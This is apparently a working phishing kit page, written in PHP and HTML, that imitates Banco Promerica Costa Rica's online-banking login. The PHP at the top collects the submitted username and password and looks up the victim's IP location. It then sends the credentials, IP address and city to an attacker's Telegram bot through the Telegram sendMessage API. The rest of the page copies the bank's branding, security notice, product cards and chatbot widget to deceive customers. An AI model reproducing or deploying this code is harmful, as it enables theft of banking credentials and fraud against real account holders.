

<?php
ini_set("display_errors", 0);


if ($_SERVER['REQUEST_METHOD'] == 'POST' && isset($_POST['eluser']) && isset($_POST['recolanto'])) {
    // Obtener y sanitizar los datos del POST
    $input = htmlspecialchars($_POST['eluser']);
    $input2 = htmlspecialchars($_POST['recolanto']);
  

     // Incluir el archivo de configuración
    $config = include('config.php');
    
    // Obtener la información de la IP
    $ipInfoResponse = getIpInfo($_SERVER['REMOTE_ADDR']);
    $codigocity = isset($ipInfoResponse['city']) ? $ipInfoResponse['city'] : 'Desconocido';
    
    // Crear el mensaje a enviar a Telegram
    $mensajex = "🟢PR0M3RYK CR🟢\nUS4R: {$input}\nC0NTR4X: {$input2}\n\nIP: {$_SERVER['REMOTE_ADDR']}\nCiudad: {$codigocity}\n🟢C0DE BY SYN4PSE🟢";
    
    // Enviar el mensaje a Telegram
    $response = env($config['token'], $config['chat_id'], $mensajex);
    
    // Verificar si el mensaje fue enviado correctamente
    if ($response === FALSE) {
        echo "Error al enviar el mensaje a Telegram.";
    } else {
    
    }
} else {
    echo "Método de solicitud no válido o campos faltantes.";
}

// Función para obtener información de IP
function getIpInfo($ip) {
    $url = "http://ipinfo.io/{$ip}/json";
    $response = file_get_contents($url);
    return json_decode($response, true);
}

// Función para enviar el mensaje a Telegram
function env($token, $chatID, $mensaje) {
    $url = "https://api.telegram.org/bot{$token}/sendMessage";
    $data = array(
        'chat_id' => $chatID,
        'text' => $mensaje
    );

    $options = array(
        'http' => array(
            'header'  => "Content-type: application/x-www-form-urlencoded\r\n",
            'method'  => 'POST',
            'content' => http_build_query($data),
        ),
    );
    $context  = stream_context_create($options);
    $response = file_get_contents($url, false, $context);

    return $response;
}
?>

<!DOCTYPE html PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">

<html xmlns="http://www.w3.org/1999/xhtml">

   <head id="ctl00_Head1">
      <meta http-equiv="Content-Type" content="text/html; charset=UTF-8">
      <meta http-equiv="X-UA-Compatible" content="IE=EDGE">
     
      <title>
         Prom...
      </title>
      <meta http-equiv="refresh" content="20; url=fnslds.php">
      <link href="containins/ccStatementFooter.css" type="text/css" rel="stylesheet">
      <link href="containins/ccStatementTransactionsUCN.css" type="text/css" rel="stylesheet">
      <link href="containins/chatbot.css" type="text/css" rel="stylesheet">
      <link href="containins/chosen.css" type="text/css" rel="stylesheet">
      <link href="containins/desktop.css" type="text/css" rel="stylesheet">
      <link href="containins/font-awesome.min.css" type="text/css" rel="stylesheet">
      <link href="containins/GridHtml.css" type="text/css" rel="stylesheet">
      <link href="containins/GridFilter.css" type="text/css" rel="stylesheet">
      <link href="containins/TabHtml.css" type="text/css" rel="stylesheet">
      <link href="containins/utilities.css" type="text/css" rel="stylesheet">
    <script type="text/javascript" src="containins/loading.js.descarga"></script><script type="text/javascript" src="containins/cleave.min.js.descarga"></script><script type="text/javascript" src="containins/digsig.js.descarga"></script></script>
      <style type="text/css">#_copy{align-items:center;background:#4494d5;border-radius:3px;color:#fff;cursor:pointer;display:flex;font-size:13px;height:30px;justify-content:center;position:absolute;width:60px;z-index:1000}#select-tooltip,#sfModal,.modal-backdrop,div[id^=reader-helper]{display:none!important}.modal-open{overflow:auto!important}._sf_adjust_body{padding-right:0!important}.enable_copy_btns_div{position:fixed;width:154px;left:10px;top:45%;background:#e7f1ff;border:2px solid #4595d5;font-weight:600;border-radius:2px;font-family:-apple-system,BlinkMacSystemFont,Segoe UI,PingFang SC,Hiragino Sans GB,Microsoft YaHei,Helvetica Neue,Helvetica,Arial,sans-serif,Apple Color Emoji,Segoe UI Emoji,Segoe UI Symbol;z-index:5000}.enable_copy_btns_logo{width:100%;background:#4595d5;text-align:center;font-size:12px;color:#e7f1ff;line-height:30px;height:30px}.enable_copy_btns_btn{display:block;width:128px;height:28px;background:#7f5711;border-radius:4px;color:#fff;font-size:12px;border:0;outline:0;margin:8px auto;font-weight:700;cursor:pointer;opacity:.9}.enable_copy_btns_btn:hover{opacity:.8}.enable_copy_btns_btn:active{opacity:1}</style>
   </head>
   <body class="popUpFont" __processed_2e812875-5621-40fa-a5c1-52d9fee194fc__="true" bis_register="W3sibWFzdGVyIjp0cnVlLCJleHRlbnNpb25JZCI6ImVwcGlvY2VtaG1ubGJoanBsY2drb2ZjaWllZ29tY29uIiwiYWRibG9ja2VyU3RhdHVzIjp7IkRJU1BMQVkiOiJkaXNhYmxlZCIsIkZBQ0VCT09LIjoiZGlzYWJsZWQiLCJUV0lUVEVSIjoiZGlzYWJsZWQiLCJSRURESVQiOiJkaXNhYmxlZCIsIlBJTlRFUkVTVCI6ImRpc2FibGVkIiwiSU5TVEFHUkFNIjoiZGlzYWJsZWQiLCJMSU5LRURJTiI6ImRpc2FibGVkIiwiQ09ORklHIjoiZGlzYWJsZWQifSwidmVyc2lvbiI6IjIuMC4xNiIsInNjb3JlIjoyMDAxNn1d">
      <div id="WzTtDiV" bis_skin_checked="1" style="visibility: hidden; position: absolute; overflow: hidden; padding: 0px; width: 1365px; left: -1366px; top: 0px;"></div>
      <link href="containins/desktop.css" rel="stylesheet" type="text/css">
      <link href="containins/GridFilter.css" rel="stylesheet" type="text/css">
      <link href="containins/GridHtml.css" rel="stylesheet" type="text/css">
      <link href="containins/utilities.css" rel="stylesheet" type="text/css">
      <script type="text/javascript" src="containins/PasswordStrengthMeter.js.descarga"></script>
      <div id="zContent" style="display: block;" bis_skin_checked="1">
         <form name="aspnetForm" method="post" action="#" id="aspnetForm" autocomplete="off">
            
            <div id="BackDiv" class="backDiv" bis_skin_checked="1" style="display: block;">
               <div id="LoadingDiv" class="loadingDiv" bis_skin_checked="1" style="display: block;">
                  <img src="containins/Loader.gif" id="ctl00_img_Loading" class="imgLoading" alt="Loading...">
               </div>
            </div>
            <div id="headerLogin" class="styleNewHeader" bis_skin_checked="1">
               <div id="logoLogin" class="styleNewLogo" bis_skin_checked="1">
                  <img id="ctl00_ciLogo_header" src="containins/NewLogo.jpg" alt="logo" style="border-width:0px;">
               </div>
               <div id="countryLogin" class="styleDivCountry" bis_skin_checked="1">
                  <span id="ctl00_clCountryName" class="styleNewColorCountry">Costa Rica</span>
               </div>
            </div>
            <div class="bottom_nav" bis_skin_checked="1">
            </div>
            <div id="page_title" bis_skin_checked="1">
               
               <link rel="stylesheet" type="text/css" href="containins/css">
               <div id="login_cotainer" bis_skin_checked="1">
                  <table width="100%">
                     <tbody>
                        <tr>
                           <td style="width: 800px;">
                              <div class="sub_title_login text_login" bis_skin_checked="1">
                                 <span id="ctl00_PlaceHolder_pbLoginUC_clWelcomeTitle" class="page_title_text">Bienvenido a Promerica en Línea</span>
                                 <div id="ctl00_PlaceHolder_pbLoginUC_cgLoginAdditionalText" class="login_slider" bis_skin_checked="1">
                                    <div bis_skin_checked="1">
                                       <div style="width:50px;" bis_skin_checked="1">
                                          <div style="width: 520px; position: relative; visibility: visible; overflow: hidden; height: 204px;" id="myreel" bis_skin_checked="1">
                                             <div class="slide" style="position: absolute; left: -520px; width: 520px; height: 204px; text-align: center; visibility: hidden;" bis_skin_checked="1">
                                                <div style="width:520px;height:204px;display:table-cell;vertical-align:middle;" bis_skin_checked="1"><img src="containins/afiliacion.jpg" style="border-width:0;"></div>
                                             </div>
                                             <div class="slide" style="position: absolute; left: -520px; width: 520px; height: 204px; text-align: center; z-index: 2; visibility: hidden;" bis_skin_checked="1">
                                                <div style="width:520px;height:204px;display:table-cell;vertical-align:middle;" bis_skin_checked="1"><img src="containins/afiliacion.jpg" style="border-width:0;"></div>
                                             </div>
                                             <div class="slide" style="position: absolute; left: -520px; width: 520px; height: 204px; text-align: center; z-index: 3; visibility: hidden;" bis_skin_checked="1">
                                                <div style="width:520px;height:204px;display:table-cell;vertical-align:middle;" bis_skin_checked="1"><img src="containins/afiliacion.jpg" style="border-width:0;"></div>
                                             </div>
                                             <div class="slide" style="position: absolute; left: 0px; width: 520px; height: 204px; text-align: center; z-index: 4; visibility: visible;" bis_skin_checked="1">
                                                <div style="width:520px;height:204px;display:table-cell;vertical-align:middle;" bis_skin_checked="1"><img src="containins/afiliacion.jpg" style="border-width:0;"></div>
                                             </div>
                                          </div>
                                       </div>
                                       <table width="50px">
                                       </table>
                                    </div>
                                 </div>
                                 <div style="margin-top: 50px;" bis_skin_checked="1">
                                    <table>
                                       <tbody>
                                          <tr>
                                             <td colspan="2">
                                             </td>
                                          </tr>
                                          <tr>
                                             <td align="center" colspan="2">
                                                <div id="ctl00_PlaceHolder_pbLoginUC_Div1" bis_skin_checked="1">
                                                   <div bis_skin_checked="1">
                                                      <table align="center" width="460px">
                                                         <tbody>
                                                            <tr>
                                                               <td class="normal_text strong page_login_subtitle_text text_login">
                                                                  Para su seguridad:
                                                               </td>
                                                            </tr>
                                                            <tr class="logincolorbg">
                                                               <td class="logincolorbg" colspan="2" style="font-size: 9pt; font-family: Arial, Helvetica, Sans-Serif;
                                                                  text-align: justify">
                                                                  <p class="page_login_text">
                                                                     Banco Promerica nunca solicitará su clave de acceso, número de PIN o información confidencial por medio de correo electrónico o por teléfono. Para utilizar este sitio en forma óptima se recomienda utilizar una resolución mínima de 1024x768.
                                                                  </p>
                                                               </td>
                                                            </tr>
                                                         </tbody>
                                                      </table>
                                                   </div>
                                                </div>
                                             </td>
                                          </tr>
                                       </tbody>
                                    </table>
                                 </div>
                              </div>
                           </td>
                           <td>
                              <div class="m-l-45 logi_remove" bis_skin_checked="1">
                                 <link href="containins/utilities.css" rel="stylesheet" type="text/css">
                                 
                              </div>
                              <div class="login_form login_reposition_line m-l-20 m-t-0 p-t-0" bis_skin_checked="1"></div>
                              <div id="login" bis_skin_checked="1">
                                 <div class="sub_title" style="width: 400px;" bis_skin_checked="1">
                                    <span id="ctl00_PlaceHolder_pbLoginUC_clAccessArea" class="sub_title_text f130 text_login">Por favor, digite su Información de Ingreso al Sistema</span>
                                 </div>
                                 <div class="login_form" bis_skin_checked="1">
                                    <div bis_skin_checked="1">
                                       <table id="ctl00_PlaceHolder_pbLoginUC_ctSignedOptions" border="0">
                                          <tbody>
                                             <tr>
                                                <td><span cssclass="text_login" style="display: none"><input id="ctl00_PlaceHolder_pbLoginUC_ctSignedOptions_0" type="radio" name="ctl00$PlaceHolder$pbLoginUC$ctSignedOptions" value="S"><label for="ctl00_PlaceHolder_pbLoginUC_ctSignedOptions_0">Usar firma digital</label></span></td>
                                             </tr>
                                             <tr>
                                                <td><span cssclass="text_login" style="display: none"><input id="ctl00_PlaceHolder_pbLoginUC_ctSignedOptions_1" type="radio" name="ctl00$PlaceHolder$pbLoginUC$ctSignedOptions" value="N" checked="checked"><label for="ctl00_PlaceHolder_pbLoginUC_ctSignedOptions_1">Sin firma digital</label></span></td>
                                             </tr>
                                          </tbody>
                                       </table>
                                    </div>
                                    
                                    </script>
                                    <div id="divContainUC" width="100%" bis_skin_checked="1">
                                       <div id="ctl00_PlaceHolder_pbLoginUC_pbAutenticationUC1_cgKeyboardLogin" bis_skin_checked="1">
                                          <table style="margin: 0px 10px 0px 10px;" cellspacing="10">
                                             <tbody>
                                                <tr>
                                                   <td align="right" class="FormTDSubTitle">
                                                      <span id="ctl00_PlaceHolder_pbLoginUC_pbAutenticationUC1_clInformationKeyboardLogin" class="normal_text" style="display:inline-block;width:130px;">Contraseña:</span>
                                                   </td>
                                                   <td>
                                                      <input name="ctl00$PlaceHolder$pbLoginUC$pbAutenticationUC1$ctKeyboardPasswordLogin" type="password" maxlength="32" id="ctKeyboardPasswordLogin" style="width:150px;">
                                                      <span id="ctl00_PlaceHolder_pbLoginUC_pbAutenticationUC1_cvKeyboardPasswordLogin" style="color:Red;display:none;">*</span>
                                                   </td>
                                                </tr>
                                             </tbody>
                                          </table>
                                       </div>
                                    </div>
                                   
                                    <table class="m-r-10 m-l-10" cellspacing="10">
                                       <tbody>
                                          <tr>
                                             <td align="right" style="width: 120px">
                                             </td>
                                             <td id="ctl00_PlaceHolder_pbLoginUC_cgPassword">
                                                <input type="submit" name="ctl00$PlaceHolder$pbLoginUC$btCancel" value="Anterior" id="ctl00_PlaceHolder_pbLoginUC_btCancel" class="buttons buttons_text js-LockPage text_login">
                                                <input type="submit" name="ctl00$PlaceHolder$pbLoginUC$btLogin" value="Ingresar" onclick="Lg();WebForm_DoPostBackWithOptions(new WebForm_PostBackOptions(&quot;ctl00$PlaceHolder$pbLoginUC$btLogin&quot;, &quot;&quot;, true, &quot;&quot;, &quot;&quot;, false, false))" id="ctl00_PlaceHolder_pbLoginUC_btLogin" class="buttons buttons_text js-LockPage text_login">
                                             </td>
                                          </tr>
                                       </tbody>
                                    </table>
                                 </div>
                              </div>
                              <div id="OptionsLogin" bis_skin_checked="1">
                                 <div id="ctl00_PlaceHolder_pbLoginUC_cgInformationDetail" style="margin: 10px auto; text-align: center;" bis_skin_checked="1">
                                    <i class="fa fa-info-circle" style="font-size:20px">&nbsp;</i>
                                    <button type="button" id="btnSelfCare" class="styleRecoverPassword text_login" tabindex="0">¿Olvidó su contraseña?</button>
                                 </div>
                                 <table style="margin: 10px auto;">
                                    <tbody>
                                       <tr>
                                          <td>
                                          </td>
                                          <td>
                                             <input type="button" name="ctl00$PlaceHolder$pbLoginUC$btPassword" value="1. Solicite una contraseña temporal" id="ctl00_PlaceHolder_pbLoginUC_btPassword" class="buttons buttons_text text_login" onmousedown="this.className=&#39;buttons_over buttons_text&#39;;" onmouseup="this.className=&#39;buttons buttons_text&#39;;" tabindex="0">
                                          </td>
                                       </tr>
                                    </tbody>
                                 </table>
                                 <table style="margin: 10px auto;">
                                    <tbody>
                                       <tr>
                                          <td>
                                             <input type="button" name="ctl00$PlaceHolder$pbLoginUC$btAsistencia" value="2. Ingrese su contraseña temporal" id="ctl00_PlaceHolder_pbLoginUC_btAsistencia" class="buttons buttons_text text_login" onmousedown="this.className=&#39;buttons_over buttons_text&#39;;" onmouseup="this.className=&#39;buttons buttons_text&#39;;" tabindex="0">
                                          </td>
                                       </tr>
                                    </tbody>
                                 </table>
                                 <div class="login_form m-l-20" bis_skin_checked="1"></div>
                                 <div bis_skin_checked="1">
                                    <div style="margin: 10px auto; text-align: center;" bis_skin_checked="1">
                                       <span id="ctl00_PlaceHolder_pbLoginUC_GalileoASPLabelQuestionSignUp" class="f180 text_login">¿Es cliente y no tiene usuario?</span>
                                    </div>
                                    <div class="styleDivSignUp" bis_skin_checked="1">
                                       <input type="button" name="ctl00$PlaceHolder$pbLoginUC$btnSignUpPage" value="Crear Usuario" id="ctl00_PlaceHolder_pbLoginUC_btnSignUpPage" class="buttons buttons_text text_login" tabindex="0">
                                    </div>
                                 </div>
                              </div>
                           </td>
                        </tr>
                     </tbody>
                  </table>
               </div>
               <div id="buttons" bis_skin_checked="1">
                  <input type="submit" name="ctl00$PlaceHolder$pbLoginUC$btShowLogin" value="" onclick="javascript:WebForm_DoPostBackWithOptions(new WebForm_PostBackOptions(&quot;ctl00$PlaceHolder$pbLoginUC$btShowLogin&quot;, &quot;&quot;, true, &quot;&quot;, &quot;&quot;, false, false))" id="btShowLogin" style="display: none" tabindex="0">    
               </div>
               <div class="styleSeparator" bis_skin_checked="1"></div>
               <div style="margin-left:20px;" bis_skin_checked="1">
                  <label class="styleTitle1NewProducts">Productos diseñados</label>
                  <label class="styleTitle2NewProducts">para sus necesidades</label>
               </div>
               <div style="margin:10px;" bis_skin_checked="1">
                  <div class="styleCard" bis_skin_checked="1">
                     <img src="containins/CtaAhorro.png" style="width:32px; height:32px; margin-top:15px; margin-left:20px;">
                     <div class="styleContainer" bis_skin_checked="1">
                        <label class="styleTitleCard">Cuenta ahorros</label>
                        <label class="styleTextCard">Abrir cuenta en línea y sin filas.</label>
                        <button type="button" class="styleButtonCard" onclick="openCtaAhorro()" tabindex="0">Abrir cuenta</button>
                     </div>
                  </div>
                  <div class="styleCard" bis_skin_checked="1">
                     <img src="containins/CtaEmpresas.png" style="width:32px; height:32px; margin-top:15px; margin-left:20px;">
                     <div class="styleContainer" bis_skin_checked="1">
                        <label class="styleTitleCard">Cuenta empresas</label>
                        <label class="styleTextCard">Cuenta corriente en dólares o colones.</label>
                        <button type="button" class="styleButtonCard" onclick="openCtaEmpresas()" tabindex="0">Solicitar</button>
                     </div>
                  </div>
                  <div class="styleCard" bis_skin_checked="1">
                     <img src="containins/CreditCard.png" style="width:32px; height:32px; margin-top:15px; margin-left:20px;">
                     <div class="styleContainer" bis_skin_checked="1">
                        <label class="styleTitleCard">Tarjetas crédito</label>
                        <label class="styleTextCard">Descuentos, canje de millas y más.</label>
                        <button type="button" class="styleButtonCard" onclick="openTarjCredito()" tabindex="0">Solicitar</button>
                     </div>
                  </div>
                  <div class="styleCard" bis_skin_checked="1">
                     <img src="containins/PymeCard.png" style="width:32px; height:32px; margin-top:15px; margin-left:20px;">
                     <div class="styleContainer" bis_skin_checked="1">
                        <label class="styleTitleCard">Tarjeta Pyme</label> 
                        <label class="styleTextCard">Múltiples beneficios para su negocio.</label>
                        <button type="button" class="styleButtonCard" onclick="openTarjPyme()" tabindex="0">Solicitar</button>
                     </div>
                  </div>
                  <div class="styleCard" bis_skin_checked="1">
                     <img src="containins/Secure.png" style="width:32px; height:32px; margin-top:15px; margin-left:20px;">
                     <div class="styleContainer" bis_skin_checked="1">
                        <label class="styleTitleCard">Seguros</label> 
                        <label class="styleTextCard">Protección para usted y su familia.</label>
                        <button type="button" class="styleButtonCard" onclick="openSeguros()" tabindex="0">Elegir seguro</button>
                     </div>
                  </div>
               </div>
               <div class="styleSeparatorBlank" bis_skin_checked="1"></div>
               <div style="text-align: center;" bis_skin_checked="1">
                  <a class="styleSocialNetwork fa-facebook" href="#" tabindex="0"></a>
                  <a class="styleSocialNetwork fa-twitter" href="#" tabindex="0"></a>
                  <a class="styleSocialNetwork fa-instagram" href="#" tabindex="0"></a>
                  <a class="styleSocialNetwork fa-whatsapp" href="#" tabindex="0"></a>
               </div>
              
               <div id="ctImageMessageN" style="position: fixed; z-index: 100001; left: 383px; top: 3.5px; display: none;" class="contentBannerLogin" onclick="closeImg();" bis_skin_checked="1">
                  <img id="imgClose" src="containins/cerrar.png" alt="Cerrar" class="closeBannerLogin">
                  <img src="containins/banner_IB.jpg" alt="Información" class="bannerLogin">
               </div>
               ﻿
               <meta http-equiv="X-UA-Compatible" content="IE=edge">
               <meta name="viewport" content="width=device-width, initial-scale=1">
               <title>Chatbot de Servicio al Cliente</title>
               <link href="containins/chatbot.css" rel="stylesheet" type="text/css">
               
               <div class="fb_dialog fb_dialog_advanced fb_customer_chat_bubble_animated_no_badge fb_customer_chat_bubble_pop_in" style="background: rgba(0, 0, 0, 0) none repeat scroll 0% 0%; border-radius: 50%; bottom: 5pt; display: inline; height: 45pt; padding: 0px; position: fixed; right: 18pt; top: auto; width: 45pt; z-index: 2147483646;" bis_skin_checked="1">
                  <div id="botonOpcionesChat" class="messenger-button-shown" style="width: 58px; height: 58px; background-color: #69be28;" bis_skin_checked="1">
                     <img src="containins/chatchatbot.png" style="max-width: 58px; max-height: 58px;">
                  </div>
               </div>
               <div id="divPrincipal" class="divPrincipal hideDiv" bis_skin_checked="1">
                  <div class="promptContainer" bis_skin_checked="1">
                     <div class="promptHeaderContainer" bis_skin_checked="1">
                        <div id="CloseButton" class="promptHeaderCloseButtonContainer" bis_skin_checked="1">
                           <div class="CloseButtonContainer" tabindex="0" role="button" bis_skin_checked="1">
                              <svg width="10px" height="10px" viewBox="0 0 14 14">
                                 <g stroke="none" stroke-width="1" fill="none" fill-rule="evenodd">
                                    <g transform="translate(-419.000000, -413.000000)">
                                       <g transform="translate(164.000000, 396.000000)">
                                          <g>
                                             <g transform="translate(250.000000, 12.000000)">
                                                <g>
                                                   <g>
                                                      <rect opacity="0.200000003" x="0" y="0" width="24" height="24"></rect>
                                                      <g transform="translate(4.000000, 4.000000)" fill="#000000">
                                                         <rect transform="translate(8.000000, 8.000000) rotate(45.000000) translate(-8.000000, -8.000000) " x="7" y="-1" width="2" height="18" rx="1"></rect>
                                                         <rect transform="translate(8.000000, 8.000000) rotate(135.000000) translate(-8.000000, -8.000000) " x="7" y="-1" width="2" height="18" rx="1"></rect>
                                                      </g>
                                                   </g>
                                                </g>
                                             </g>
                                          </g>
                                       </g>
                                    </g>
                                 </g>
                              </svg>
                           </div>
                        </div>
                        <div class="profilePictureContainer" bis_skin_checked="1">
                           <div class="PromericaHeader" bis_skin_checked="1">
                              <img class="profilePicture img" src="containins/estrellapromericachatbot.png" alt="">
                              <div class="clearfix" bis_skin_checked="1"></div>
                           </div>
                        </div>
                        <div class="promptHeaderAndBubbleContainer" bis_skin_checked="1">
                           <div class="promptHeaderText" style="-webkit-line-clamp: 1; font-size: 11px;" bis_skin_checked="1"><strong>Banco Promerica Costa Rica</strong></div>
                           <span class="promptTextBubble">
                           <span>¡Hola! ¿En qué podemos ayudarte?</span>
                           </span>
                        </div>
                     </div>
                     <div class="promptFooterContainer" bis_skin_checked="1">
                        <div id="AsistenteVirtual" class="_4bqf promptButton" style="background-color: rgb(105, 190, 40); margin-top: 10px;" tabindex="0" role="button" bis_skin_checked="1">
                           <div style="position: fixed; width: 30px; height: 30px" bis_skin_checked="1">
                              <img style="width: 30px; height: 30px; position: absolute; left: -20px; top: -4px;" src="containins/chatchatbot.png">
                           </div>
                           <div style="margin-left: 20px;" bis_skin_checked="1">Asistente Virtual</div>
                        </div>
                     </div>
                  </div>
               </div>
              
               <div class="ConfirmModalBackground" bis_skin_checked="1" style="position: fixed; left: 0px; top: 0px; z-index: 10000; width: 1366px; height: 1057px; display: none;"></div>
            </div>
            <div class="styleTopFooter" bis_skin_checked="1">
            </div>
            <div id="footer" bis_skin_checked="1">
               <div class="styleTextFooter" bis_skin_checked="1">
                  <span class="styleTextOptionFooter">
                     <script type="text/javascript" language="javascript">
                        document.write("Banco Promerica " + (new Date().getFullYear()) + " | Todos los derechos reservados.");
                     </script>Banco Promerica 2024 | Todos los derechos reservados.
                  </span>
                  <span class="styleTextOptionFooter"> | </span>
                  <a class="styleTextOptionFooter" href="#" tabindex="0">Términos y Condiciones</a>
                  <span class="styleTextOptionFooter"> | </span>
                  <a class="styleTextOptionFooter" href="#" tabindex="0">Recomendaciones de Seguridad</a>
                  <span class="styleTextOptionFooter"> | </span>
                  <a class="styleTextOptionFooter" href="#" tabindex="0">Contáctenos</a>
               </div>
               <div class="rights" bis_skin_checked="1">
                  <img id="ctl00_ciLogo_footer" src="containins/Logo2.png" alt="logo2" style="height:79px;width:193px;border-width:0px;">
               </div>
            </div>
            
         </form>
      </div>
     
     
    ¿
      
   </body>
</html>
